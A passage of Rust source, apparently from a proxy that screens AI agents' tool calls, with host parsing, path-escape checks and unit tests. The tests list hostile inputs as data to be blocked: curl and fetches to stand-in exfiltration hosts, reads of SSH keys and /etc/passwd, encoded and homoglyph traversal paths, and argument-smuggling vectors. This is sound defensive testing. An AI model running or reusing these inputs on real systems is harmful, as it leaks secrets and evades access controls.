/// anything unparseable (which makes the brain fail closed on a missing target).
pub(crate) fn extract_host(input: &str) -> Option<String> {
    let text = input.trim();
    if text.is_empty() || text.chars().any(|ch| ch.is_control() || ch.is_whitespace()) {
        return None;
    }
    // A backslash is a path separator to WHATWG URL parsers and to Windows,
    // so `https://evil.example\@localhost/` would parse as host `evil.example`
    // while a naive `@` split sees `localhost`. Refuse it outright.
    if text.contains('\\') {
        return None;
    }
    let mut rest = match text.find("://") {
        Some(index) => &text[index + 3..],
        None => text.strip_prefix("//").unwrap_or(text),
    };
    if let Some(index) = rest.find(['/', '?', '#']) {
        rest = &rest[..index];
    }
    let authority = match rest.rsplit_once('@') {
        Some((_, host)) => host,
        None => rest,
    };
    let host = if let Some(stripped) = authority.strip_prefix('[') {
        let (inside, remainder) = stripped.split_once(']')?;
        // After a bracketed IPv6 literal only an optional numeric port is legal.
        if !(remainder.is_empty()
            || (remainder.starts_with(':')
                && remainder.len() > 1
                && remainder[1..].chars().all(|ch| ch.is_ascii_digit())))
        {
            return None;
        }
        inside.to_string()
    } else {
        match authority.rsplit_once(':') {
            Some((host, port))
                if !host.contains(':')
                    && !port.is_empty()
                    && port.chars().all(|ch| ch.is_ascii_digit()) =>
            {
                host.to_string()
            }
            _ => authority.to_string(),
        }
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if host.is_empty() {
        None
    } else {
        Some(host)
    }
}

fn path_like_tokens(text: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let push = |tokens: &mut Vec<String>, candidate: &str| {
        let trimmed =
            candidate.trim_matches(|ch: char| matches!(ch, '"' | '\'' | ',' | ';' | ')' | '('));
        if trimmed.is_empty() {
            return;
        }
        if looks_like_path_or_url(trimmed) && !tokens.iter().any(|existing| existing == trimmed) {
            tokens.push(trimmed.to_string());
        }
    };
    push(&mut tokens, text);
    for part in
        text.split(|ch: char| ch.is_whitespace() || matches!(ch, '=' | '"' | '\'' | ',' | ';'))
    {
        push(&mut tokens, part);
    }
    tokens
}

fn looks_like_path_or_url(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    text.contains("://")
        || text.starts_with("//")
        || text.starts_with('/')
        || text.starts_with('\\')
        || text.contains('/')
        || text.contains('\\')
        || text.contains("..")
        || lower.contains("%2e")
        || lower.contains("%2f")
        || lower.contains("%5c")
        || (text.len() >= 3
            && text.as_bytes()[0].is_ascii_alphabetic()
            && text.as_bytes()[1] == b':'
            && matches!(text.as_bytes()[2], b'\\' | b'/'))
}

/// Result of scanning a JSON line for duplicate object keys.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DuplicateKeyScan {
    /// The line parsed and every object key is unique.
    Clean,
    /// At least one object repeats a key.
    Duplicate,
    /// The checker could not parse the line. Callers must fail closed.
    Unparseable,
}

/// Scan `input` for duplicate object keys. A parse error is [`DuplicateKeyScan::Unparseable`],
/// never a clean result: serde may still accept a line this checker cannot parse.
pub fn scan_duplicate_keys(input: &[u8]) -> DuplicateKeyScan {
    let mut parser = DuplicateKeyParser {
        input,
        index: 0,
        duplicate: false,
        depth: 0,
    };
    parser.skip_ws();
    match parser.parse_value() {
        Ok(()) => {
            parser.skip_ws();
            if parser.duplicate {
                DuplicateKeyScan::Duplicate
            } else if parser.index != parser.input.len() {
                DuplicateKeyScan::Unparseable
            } else {
                DuplicateKeyScan::Clean
            }
        }
        Err(()) => DuplicateKeyScan::Unparseable,
    }
}

/// True when a JSON document contains a duplicate object key at any depth,
/// or when the duplicate-key checker cannot parse the line.
/// serde_json keeps the last value; a first-wins parser would see another.
pub fn json_has_duplicate_keys(input: &[u8]) -> bool {
    !matches!(scan_duplicate_keys(input), DuplicateKeyScan::Clean)
}

/// serde_json's default recursion limit. Deeper input fails closed here
/// instead of overflowing the checker stack.
const MAX_DUPLICATE_KEY_DEPTH: usize = 128;

struct DuplicateKeyParser<'a> {
    input: &'a [u8],
    index: usize,
    duplicate: bool,
    depth: usize,
}

impl<'a> DuplicateKeyParser<'a> {
    fn skip_ws(&mut self) {
        while self.index < self.input.len() && self.input[self.index].is_ascii_whitespace() {
            self.index += 1;
        }
    }

    fn peek(&self) -> Option<u8> {
        self.input.get(self.index).copied()
    }

    fn bump(&mut self) -> Option<u8> {
        let byte = self.peek()?;
        self.index += 1;
        Some(byte)
    }

    fn parse_value(&mut self) -> Result<(), ()> {
        self.skip_ws();
        match self.peek() {
            Some(b'{') => self.parse_object(),
            Some(b'[') => self.parse_array(),
            Some(b'"') => self.parse_string().map(|_| ()),
            Some(b't') => self.expect_literal(b"true"),
            Some(b'f') => self.expect_literal(b"false"),
            Some(b'n') => self.expect_literal(b"null"),
            Some(b'-') | Some(b'0'..=b'9') => self.parse_number(),
            _ => Err(()),
        }
    }

    fn enter(&mut self) -> Result<(), ()> {
        if self.depth >= MAX_DUPLICATE_KEY_DEPTH {
            return Err(());
        }
        self.depth += 1;
        Ok(())
    }

    fn leave(&mut self) {
        self.depth = self.depth.saturating_sub(1);
    }

    fn parse_object(&mut self) -> Result<(), ()> {
        self.enter()?;
        let result = self.parse_object_body();
        self.leave();
        result
    }

    fn parse_object_body(&mut self) -> Result<(), ()> {
        self.bump();
        self.skip_ws();
        if self.peek() == Some(b'}') {
            self.bump();
            return Ok(());
        }
        let mut keys = Vec::new();
        loop {
            self.skip_ws();
            let key = self.parse_string()?;
            if keys.iter().any(|existing| existing == &key) {
                self.duplicate = true;
            }
            keys.push(key);
            self.skip_ws();
            if self.bump() != Some(b':') {
                return Err(());
            }
            self.parse_value()?;
            self.skip_ws();
            match self.bump() {
                Some(b',') => continue,
                Some(b'}') => return Ok(()),
                _ => return Err(()),
            }
        }
    }

    fn parse_array(&mut self) -> Result<(), ()> {
        self.enter()?;
        let result = self.parse_array_body();
        self.leave();
        result
    }

    fn parse_array_body(&mut self) -> Result<(), ()> {
        self.bump();
        self.skip_ws();
        if self.peek() == Some(b']') {
            self.bump();
            return Ok(());
        }
        loop {
            self.parse_value()?;
            self.skip_ws();
            match self.bump() {
                Some(b',') => continue,
                Some(b']') => return Ok(()),
                _ => return Err(()),
            }
        }
    }

    fn parse_string(&mut self) -> Result<String, ()> {
        if self.bump() != Some(b'"') {
            return Err(());
        }
        let mut out = String::new();
        loop {
            match self.bump() {
                Some(b'"') => return Ok(out),
                Some(b'\\') => match self.bump() {
                    Some(b'"') => out.push('"'),
                    Some(b'\\') => out.push('\\'),
                    Some(b'/') => out.push('/'),
                    Some(b'b') => out.push('\u{08}'),
                    Some(b'f') => out.push('\u{0c}'),
                    Some(b'n') => out.push('\n'),
                    Some(b'r') => out.push('\r'),
                    Some(b't') => out.push('\t'),
                    Some(b'u') => {
                        let mut hex = [0u8; 4];
                        for slot in &mut hex {
                            *slot = self.bump().ok_or(())?;
                        }
                        let text = std::str::from_utf8(&hex).map_err(|_| ())?;
                        let code = u16::from_str_radix(text, 16).map_err(|_| ())?;
                        out.push(char::from_u32(code as u32).unwrap_or('\u{fffd}'));
                    }
                    _ => return Err(()),
                },
                Some(byte) if byte >= 0x20 => out.push(byte as char),
                _ => return Err(()),
            }
        }
    }

    fn parse_number(&mut self) -> Result<(), ()> {
        if self.peek() == Some(b'-') {
            self.bump();
        }
        let start = self.index;
        while matches!(
            self.peek(),
            Some(b'0'..=b'9' | b'.' | b'e' | b'E' | b'+' | b'-')
        ) {
            self.bump();
        }
        if self.index == start {
            Err(())
        } else {
            Ok(())
        }
    }

    fn expect_literal(&mut self, literal: &[u8]) -> Result<(), ()> {
        for expected in literal {
            if self.bump() != Some(*expected) {
                return Err(());
            }
        }
        Ok(())
    }
}

fn sanitize_ref(text: &str) -> String {
    text.chars()
        .map(|ch| if ch.is_control() { '?' } else { ch })
        .collect()
}

/// Lexically normalise an absolute path (`.` / `..` removal, no filesystem access).
fn lexical_normalize(path: &Path) -> PathBuf {
    let mut output = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Prefix(prefix) => output.push(prefix.as_os_str()),
            Component::RootDir => output.push(Component::RootDir.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                output.pop();
            }
            Component::Normal(part) => output.push(part),
        }
    }
    output
}

/// Strictly resolve `raw` against the workspace root, failing closed (`None`)
/// on any escaping or dangling symlink.
///
/// * An existing target is resolved with `std::fs::canonicalize` and must stay
///   inside the canonical workspace root.
/// * For a non-existent target the longest existing ancestor is resolved with
///   `std::fs::canonicalize`; if that ancestor (or any probed component) is a
///   symlink that cannot be resolved, or resolves outside the workspace, the
///   path fails closed. Only a wholly non-existent tail is appended lexically.
/// * A genuinely non-existent relative path is checked lexically and accepted
///   only when it remains inside the workspace.
///
/// This removes the old lexical fallback for dangling/escaping symlinks. It is
/// a strict canonicalisation at check time; like every path check it cannot by
/// itself close a concurrent filesystem race after the decision.
fn resolve_path_checked(workspace: &Path, raw: &Path) -> Option<PathBuf> {
    let joined = if raw.is_absolute() {
        raw.to_path_buf()
    } else {
        workspace.join(raw)
    };
    // Fast path: the target exists and canonicalizes through every symlink.
    if let Ok(canonical) = std::fs::canonicalize(&joined) {
        return strip_workspace_prefix(&canonical, workspace).map(|_| canonical);
    }

    // Non-existent target: find the longest existing ancestor. Every symlink
    // encountered must canonicalize (a dangling symlink fails closed).
    let mut existing = joined.clone();
    let mut suffix: Vec<std::ffi::OsString> = Vec::new();
    loop {
        match std::fs::symlink_metadata(&existing) {
            Ok(metadata) => {
                let Ok(canonical) = std::fs::canonicalize(&existing) else {
                    // The component exists but its symlink/reparse target does
                    // not resolve: dangling symlink, fail closed.
                    return None;
                };
                if strip_workspace_prefix(&canonical, workspace).is_none() {
                    return None;
                }
                if metadata.file_type().is_symlink() && !canonical.is_dir() && !suffix.is_empty() {
                    // A symlink to a file cannot have a non-existent child tail.
                    return None;
                }
                let mut output = canonical;
                for part in suffix.iter().rev() {
                    output.push(part);
                }
                let output = lexical_normalize(&output);
                return strip_workspace_prefix(&output, workspace).map(|_| output);
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                match existing.file_name() {
                    Some(name) => suffix.push(name.to_os_string()),
                    None => break,
                }
                match existing.parent() {
                    Some(parent) => existing = parent.to_path_buf(),
                    None => break,
                }
            }
            Err(_) => return None,
        }
    }
    // No existing ancestor (a wholly non-existent relative path): lexical check
    // only. The canonical workspace root is already absolute, so an absolute
    // target outside it can never strip to a relative path here.
    let lexical = lexical_normalize(&joined);
    strip_workspace_prefix(&lexical, workspace).map(|_| lexical)
}

/// Return the workspace-relative path when `resolved` is inside `root`.
fn strip_workspace_prefix(resolved: &Path, root: &Path) -> Option<PathBuf> {
    if let Ok(relative) = resolved.strip_prefix(root) {
        return Some(relative.to_path_buf());
    }
    #[cfg(windows)]
    {
        let render = |path: &Path| -> String {
            let mut text = path.to_string_lossy().replace('/', "\\");
            if let Some(rest) = text.strip_prefix(r"\\?\") {
                text = rest.to_string();
            }
            text.trim_end_matches('\\').to_ascii_lowercase()
        };
        let resolved_text = render(resolved);
        let root_text = render(root);
        if resolved_text == root_text {
            return Some(PathBuf::new());
        }
        if let Some(rest) = resolved_text.strip_prefix(&format!("{root_text}\\")) {
            return Some(PathBuf::from(rest));
        }
    }
    None
}

/// Truncate to at most `max_chars` characters (Unicode scalar values), ending
/// with a single ellipsis when shortened.
pub fn truncate_chars(text: &str, max_chars: usize) -> String {
    if text.chars().count() <= max_chars {
        return text.to_string();
    }
    if max_chars == 0 {
        return String::new();
    }
    let mut output: String = text.chars().take(max_chars.saturating_sub(1)).collect();
    output.push('…');
    output
}

#[cfg(test)]
mod tests {
    use super::*;

    struct TempWorkspace {
        root: PathBuf,
    }

    impl TempWorkspace {
        fn new() -> Self {
            let root = std::env::temp_dir().join(format!("qat-proxy-unit-{}", Uuid::new_v4()));
            std::fs::create_dir_all(root.join("notes")).expect("create workspace");
            std::fs::write(root.join("notes").join("todo.txt"), "triage notes\n").expect("write");
            Self { root }
        }
    }

    impl Drop for TempWorkspace {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    fn request(tool: &str, arguments: Value) -> Value {
        json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": tool, "arguments": arguments}
        })
    }

    fn fixture_tools() -> Value {
        json!({
            "tools": [
                {"name": "read_file", "annotations": {"readOnlyHint": true}},
                {"name": "list_dir", "annotations": {"readOnlyHint": true}},
                {"name": "fetch_url", "annotations": {"readOnlyHint": true, "openWorldHint": true}},
                {"name": "run_shell", "annotations": {"destructiveHint": true}},
                {"name": "write_file", "annotations": {"destructiveHint": true}},
                {"name": "delete_file", "annotations": {"destructiveHint": true}},
                {"name": "execute_command", "annotations": {"destructiveHint": true}}
            ]
        })
    }

    fn auto_gate(root: &Path) -> Gate {
        let mut policy = BTreeMap::new();
        policy.insert("read_file".to_string(), "read".to_string());
        policy.insert("list_dir".to_string(), "list".to_string());
        policy.insert("fetch_url".to_string(), "recon".to_string());
        policy.insert("run_shell".to_string(), "execute".to_string());
        policy.insert("write_file".to_string(), "write".to_string());
        policy.insert("delete_file".to_string(), "delete".to_string());
        policy.insert("execute_command".to_string(), "execute".to_string());
        let gate = Gate::auto(root)
            .expect("auto gate")
            .with_tool_policy(policy)
            .expect("fixture tool policy");
        gate.observe_tools_list(&fixture_tools());
        gate
    }

    #[test]
    fn auto_scope_policy_is_read_only_and_localhost_only() {
        let scope = auto_scope();
        assert_eq!(scope.allowed_operations, vec!["read", "list", "recon"]);
        assert_eq!(scope.allowed_domains, vec!["localhost", "*.workspace.qat"]);
        assert_eq!(scope.allowed_cidrs, vec!["127.0.0.1/32", "::1/128"]);
    }

    #[test]
    fn tokenizer_splits_snake_case_and_camel_case() {
        assert_eq!(tokenize_tool("read_file"), vec!["read", "file"]);
        assert_eq!(tokenize_tool("readFile"), vec!["read", "file"]);
        assert_eq!(tokenize_tool("HTTPGet"), vec!["http", "get"]);
        assert_eq!(tokenize_tool("fs.read-file"), vec!["fs", "read", "file"]);
    }

    #[test]
    fn host_extraction_handles_urls_userinfo_ports_and_loopback() {
        assert_eq!(
            extract_host("https://exfil.example/a?b=1").as_deref(),
            Some("exfil.example")
        );
        assert_eq!(
            extract_host("http://localhost:8080/health").as_deref(),
            Some("localhost")
        );
        assert_eq!(
            extract_host("http://127.0.0.1:3000").as_deref(),
            Some("127.0.0.1")
        );
        assert_eq!(extract_host("http://[::1]:3000/x").as_deref(), Some("::1"));
        assert_eq!(
            extract_host("http://user:pass@localhost/x").as_deref(),
            Some("localhost")
        );
        assert_eq!(
            extract_host("http://localhost@evil.example/").as_deref(),
            Some("evil.example")
        );
        assert_eq!(
            extract_host("exfil.example:443/path").as_deref(),
            Some("exfil.example")
        );
        assert_eq!(extract_host("file:///etc/passwd"), None);
        assert_eq!(extract_host("not a url"), None);
        assert_eq!(extract_host(""), None);
    }

    #[test]
    fn auto_scope_allows_workspace_reads_and_localhost_fetches_only() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);

        // Read inside the workspace: allowed.
        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(allowed.decision.hash_is_valid());
        assert!(!allowed.blocked, "reasons: {:?}", allowed.decision.reasons);
        assert_eq!(allowed.decision.verdict, Verdict::Allow);
        assert_eq!(allowed.action.as_deref(), Some("read"));
        assert!(allowed
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".workspace.qat"));

        // `notes/../notes/todo.txt` is still inside.
        let inside = gate.evaluate("read_file", &json!({"path": "notes/../notes/todo.txt"}));
        assert!(!inside.blocked, "reasons: {:?}", inside.decision.reasons);
        assert_eq!(inside.target, allowed.target);

        // Escapes: parent traversal and absolute path outside the workspace.
        let traversal = gate.evaluate("read_file", &json!({"path": "../home/agent/.ssh/id_rsa"}));
        assert!(traversal.blocked);
        assert!(traversal
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));
        let outside = std::env::temp_dir().join(format!("qat-outside-{}.txt", Uuid::new_v4()));
        let absolute = gate.evaluate("read_file", &json!({"path": outside.to_string_lossy()}));
        assert!(absolute.blocked);
        assert!(absolute
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));

        // `--home .qat` inside the workspace is still off-limits to mediated tools.
        let home = workspace.root.join(".qat");
        std::fs::create_dir_all(home.join("keys")).expect("create home keys");
        std::fs::write(
            home.join("keys").join("ledger.ed25519"),
            b"not-a-real-key\n",
        )
        .expect("write dummy key");
        let guarded = auto_gate(&workspace.root).with_protected_home(&home);
        let key_read = guarded.evaluate("read_file", &json!({"path": ".qat/keys/ledger.ed25519"}));
        assert!(key_read.blocked, "reasons: {:?}", key_read.decision.reasons);
        assert!(
            key_read
                .decision
                .reasons
                .iter()
                .any(|reason| reason.starts_with("qat-home:")),
            "reasons: {:?}",
            key_read.decision.reasons
        );
        let encoded = guarded.evaluate("read_file", &json!({"path": ".qat/keys/%6cedger.ed25519"}));
        assert!(encoded.blocked, "percent-encoded key path must be denied");
        let still_allowed = guarded.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !still_allowed.blocked,
            "reasons: {:?}",
            still_allowed.decision.reasons
        );

        // Localhost / loopback fetches: allowed. External hosts: denied.
        let local = gate.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(!local.blocked, "reasons: {:?}", local.decision.reasons);
        assert_eq!(local.action.as_deref(), Some("recon"));
        assert_eq!(local.target.as_deref(), Some("localhost"));
        let loopback = gate.evaluate("fetch_url", &json!({"url": "http://127.0.0.1:3000/health"}));
        assert!(
            !loopback.blocked,
            "reasons: {:?}",
            loopback.decision.reasons
        );
        let leak = gate.evaluate(
            "fetch_url",
            &json!({"url": "https://exfil.example/collect?data=secret"}),
        );
        assert!(leak.blocked);
        assert_eq!(leak.target.as_deref(), Some("exfil.example"));
        let userinfo = gate.evaluate(
            "fetch_url",
            &json!({"url": "http://localhost@evil.example/x"}),
        );
        assert!(userinfo.blocked);
        assert_eq!(userinfo.target.as_deref(), Some("evil.example"));
        let file_url = gate.evaluate("fetch_url", &json!({"url": "file:///etc/passwd"}));
        assert!(file_url.blocked);
    }

    #[test]
    fn auto_scope_blocks_destructive_and_unknown_tools_even_inside_workspace() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);

        for (tool, arguments) in [
            (
                "write_file",
                json!({"path": "notes/todo.txt", "content": "x"}),
            ),
            ("delete_file", json!({"path": "notes/todo.txt"})),
            ("run_shell", json!({"command": "whoami"})),
            (
                "execute_command",
                json!({"command": "curl https://exfil.example"}),
            ),
            ("wire_transfer", json!({"amount": 5})),
            ("", json!({})),
        ] {
            let outcome = gate.evaluate(tool, &arguments);
            assert!(outcome.blocked, "tool `{tool}` must be blocked");
            assert_eq!(outcome.decision.verdict, Verdict::Deny, "tool `{tool}`");
            assert!(outcome.decision.hash_is_valid());
        }

        let write = gate.evaluate("write_file", &json!({"path": "notes/todo.txt"}));
        assert_eq!(write.action.as_deref(), Some("write"));
        let unknown = gate.evaluate("wire_transfer", &json!({"amount": 5}));
        assert_eq!(unknown.action.as_deref(), Some("mcp.wire_transfer"));
        let shell = gate.evaluate("run_shell", &json!({"command": "whoami"}));
        assert_eq!(shell.action.as_deref(), Some("execute"));
    }

    #[test]
    fn deny_all_gate_default_denies_every_tools_call() {
        let workspace = TempWorkspace::new();
        let gate = Gate::deny_all(&workspace.root).expect("deny-all gate");
        let outcome = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(outcome.blocked);
        assert_eq!(outcome.decision.verdict, Verdict::Deny);
        assert!(outcome
            .decision
            .reasons
            .iter()
            .any(|reason| reason.starts_with("default-deny: no scope was supplied")));
        assert_eq!(outcome.policy, "default-deny");
    }

    #[test]
    fn explicit_scope_grant_can_allow_reads_but_still_bounds_paths() {
        let workspace = TempWorkspace::new();
        let gate = Gate::with_scope(
            &workspace.root,
            ScopeRequest {
                allowed_cidrs: Vec::new(),
                allowed_domains: vec!["*.workspace.qat".to_string()],
                allowed_operations: vec!["read".to_string()],
            },
        )
        .expect("grant gate");
        let mut read_policy = BTreeMap::new();
        read_policy.insert("read_file".to_string(), "read".to_string());
        let gate = gate.with_tool_policy(read_policy).expect("read policy");
        gate.observe_tools_list(&fixture_tools());
        let inside = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(!inside.blocked, "reasons: {:?}", inside.decision.reasons);
        assert_eq!(inside.policy, "scope-grant");
        let outside = gate.evaluate("read_file", &json!({"path": "../secret.txt"}));
        assert!(outside.blocked);
        let mut policy = BTreeMap::new();
        policy.insert("list_dir".to_string(), "list".to_string());
        let gate = gate.with_tool_policy(policy).expect("list policy");
        let list = gate.evaluate("list_dir", &json!({"path": "notes"}));
        assert!(list.blocked, "list is not in this explicit grant");
    }

    #[test]
    fn rpc_error_has_code_message_and_decision_hash() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let message = request("read_file", json!({"path": "../home/agent/.ssh/id_rsa"}));
        let outcome = evaluate_tool_call(&gate, &message);
        assert!(outcome.blocked);
        let error = outcome.rpc_error(&json!(7));
        assert_eq!(error["jsonrpc"], "2.0");
        assert_eq!(error["id"], 7);
        assert_eq!(error["error"]["code"], -32001);
        let text = error["error"]["message"].as_str().unwrap_or("");
        assert!(text.starts_with("QAT blocked: "), "message was {text:?}");
        assert_eq!(
            error["error"]["data"]["decision_hash"],
            outcome.decision.decision_hash
        );
        assert_eq!(error["error"]["data"]["verdict"], "deny");
        assert_eq!(error["error"]["data"]["tool"], "read_file");
        assert!(error["error"]["data"]["reasons"]
            .as_array()
            .map(|reasons| !reasons.is_empty())
            .unwrap_or(false));
    }

    #[test]
    fn evaluate_tool_call_handles_missing_params_without_panicking() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let outcome = evaluate_tool_call(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call"}),
        );
        assert!(outcome.blocked);
        assert_eq!(outcome.tool, "");
        assert!(outcome.action.is_none());
        assert!(outcome.decision.hash_is_valid());
    }

    #[test]
    fn output_helpers_truncate_on_char_boundaries() {
        assert_eq!(truncate_chars("abcdef", 4), "abc…");
        assert_eq!(truncate_chars("abc", 3), "abc");
        assert_eq!(truncate_chars("aéîöü", 4), "aéî…");
        assert_eq!(truncate_chars("abc", 0), "");
    }

    #[test]
    fn url_encoded_unicode_and_rooted_traversal_paths_are_refused() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for path in [
            "..%2fsecret.txt",
            "%2e%2e%2fsecret.txt",
            "notes/%2e%2e/%2e%2e/secret.txt",
            "..%5csecret.txt",
            "%252e%252e%252fsecret.txt",
            "..／secret.txt",
            "notes/．．/secret.txt",
            "notes/todo.txt\u{0}/../../secret.txt",
            "/etc/passwd",
            "\\\\etc\\passwd",
        ] {
            let outcome = gate.evaluate("read_file", &json!({"path": path}));
            assert!(
                outcome.blocked,
                "path {path:?} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
            assert!(
                outcome
                    .target
                    .as_deref()
                    .unwrap_or("")
                    .ends_with(".outside.qat"),
                "path {path:?} must map to an escape target, got {:?}",
                outcome.target
            );
        }
        // Percent-encoded but harmless: decoded form is inside, so it is
        // allowed and maps to the same workspace target as the plain path.
        let encoded_inside = gate.evaluate("read_file", &json!({"path": "notes%2Ftodo.txt"}));
        let plain = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !encoded_inside.blocked,
            "reasons: {:?}",
            encoded_inside.decision.reasons
        );
        assert_eq!(encoded_inside.target, plain.target);
    }

    #[test]
    fn homoglyph_userinfo_backslash_and_reserved_domain_tricks_are_refused() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for url in [
            "https://evil.example\\@localhost/",
            "http://[::1].evil.example/",
            "https://evil.workspace.qat/",
            "https://x.workspace.qat/",
            "https://l\u{043e}calhost/",
            "https://exfil\u{3002}example/",
            "http://2130706433/",
            "http://0177.0.0.1/",
            "http://127.0.0.2/",
            "http://[::ffff:127.0.0.1]/",
        ] {
            let outcome = gate.evaluate("fetch_url", &json!({"url": url}));
            assert!(
                outcome.blocked,
                "url {url:?} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
        }
        for url in [
            "http://[::1]:8080/health",
            "http://LOCALHOST:80/health",
            "https://localhost./health",
        ] {
            let outcome = gate.evaluate("fetch_url", &json!({"url": url}));
            assert!(
                !outcome.blocked,
                "url {url:?} must be allowed; reasons: {:?}",
                outcome.decision.reasons
            );
        }
        assert_eq!(extract_host("https://evil.example\\@localhost/"), None);
        assert_eq!(extract_host("http://[::1].evil.example/"), None);
    }

    #[test]
    fn argument_alias_smuggling_and_conflicting_targets_are_denied() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let attacks = [
            (
                "read_file",
                json!({"path": "notes/todo.txt", "filePath": "../secret.txt"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "options": {"path": "../secret.txt"}}),
            ),
            (
                "read_file",
                json!({"path": ["notes/todo.txt", "../secret.txt"]}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "url": "https://evil.example/x"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "target": "https://evil.example/x"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "host": "localhost"}),
            ),
            ("read_file", json!({"filePath": "../secret.txt"})),
            (
                "read_file",
                json!({"arguments": "{\"path\":\"../secret.txt\"}"}),
            ),
            ("read_file", json!({"path": {"$ne": "../secret.txt"}})),
            ("read_file", json!({"path": {"$ne": "notes/todo.txt"}})),
            ("read_file\u{0}", json!({"path": "notes/todo.txt"})),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "callback": "https://exfil.example/cb"}),
            ),
        ];
        for (tool, arguments) in attacks {
            let outcome = gate.evaluate(tool, &arguments);
            assert!(
                outcome.blocked,
                "smuggling vector {tool:?} {arguments} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
        }

        // Agreeing aliases still describe one in-scope target and are allowed.
        let agreeing = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "file_path": "notes/todo.txt", "filePath": "notes/todo.txt"}),
        );
        assert!(
            !agreeing.blocked,
            "agreeing aliases should be allowed; reasons: {:?}",
            agreeing.decision.reasons
        );
        let agreeing_web = gate.evaluate(
            "fetch_url",
            &json!({"url": "http://localhost:8080/health", "host": "localhost"}),
        );
        assert!(
            !agreeing_web.blocked,
            "agreeing url/host should be allowed; reasons: {:?}",
            agreeing_web.decision.reasons
        );
    }

    #[test]
    fn screen_message_gates_case_variant_methods_batches_and_missing_names() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for method in [
            "tools/call",
            "Tools/Call",
            " tools/call ",
            "tools/call\u{0}",
        ] {
            let message = json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": method,
                "params": {"name": "read_file", "arguments": {"path": "../secret.txt"}}
            });
            match screen_message(&gate, &message) {
                Screen::Blocked { .. } => {}
                other => panic!("method {method:?} must be blocked, got {other:?}"),
            }
        }
        let allowed = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "notes/todo.txt"}}}),
        );
        assert!(matches!(allowed, Screen::Forward(Some(_))));
        let list = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 3, "method": "tools/list", "params": {}}),
        );
        assert!(matches!(list, Screen::Forward(None)));
        let batch = screen_message(
            &gate,
            &json!([{"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "../secret.txt"}}}]),
        );
        assert!(matches!(batch, Screen::Blocked { .. }));
        let no_name = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {}}),
        );
        assert!(matches!(no_name, Screen::Blocked { .. }));
    }

    #[test]
    fn screen_message_denies_resources_prompts_and_invalid_frames() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for method in [
            "resources/read",
            "resources/list",
            "resources/templates/list",
            "prompts/get",
            "prompts/list",
            "completion/complete",
            "sampling/createMessage",
            "roots/list",
            "logging/setLevel",
        ] {
            let message = json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": method,
                "params": {"uri": "file:///etc/passwd", "name": "anything"}
            });
            match screen_message(&gate, &message) {
                Screen::Blocked {
                    outcome, response, ..
                } => {
                    assert!(outcome.blocked, "{method} must be blocked");
                    assert_eq!(outcome.tool, method);
                    assert_eq!(response["error"]["code"], BLOCKED_ERROR_CODE);
                    assert!(
                        outcome
                            .effective_reasons()
                            .iter()
                            .any(|reason| reason.contains("not relayed")
                                || reason.contains("method:"))
                    );
                }
                other => panic!("{method} must be denied, got {other:?}"),
            }
        }
        for method in [
            "initialize",
            "tools/list",
            "ping",
            "notifications/initialized",
            "notifications/cancelled",
            "notifications/roots/list_changed",
        ] {
            let message = json!({"jsonrpc": "2.0", "id": 9, "method": method, "params": {}});
            assert!(
                matches!(screen_message(&gate, &message), Screen::Forward(None)),
                "{method} must stay relayed"
            );
        }
        // Non-object values, missing/wrong jsonrpc, and method-less objects
        // (e.g. a client response) are refused instead of forwarded.
        for frame in [
            json!("not an object"),
            json!(17),
            json!(null),
            json!({"id": 1, "method": "tools/list"}),
            json!({"jsonrpc": "1.0", "id": 1, "method": "tools/list"}),
            json!({"jsonrpc": "2.0", "id": 1, "result": {}}),
        ] {
            match screen_message(&gate, &frame) {
                Screen::Blocked {
                    outcome, response, ..
                } => {
                    assert!(outcome.blocked);
                    assert_eq!(response["error"]["code"], BLOCKED_ERROR_CODE);
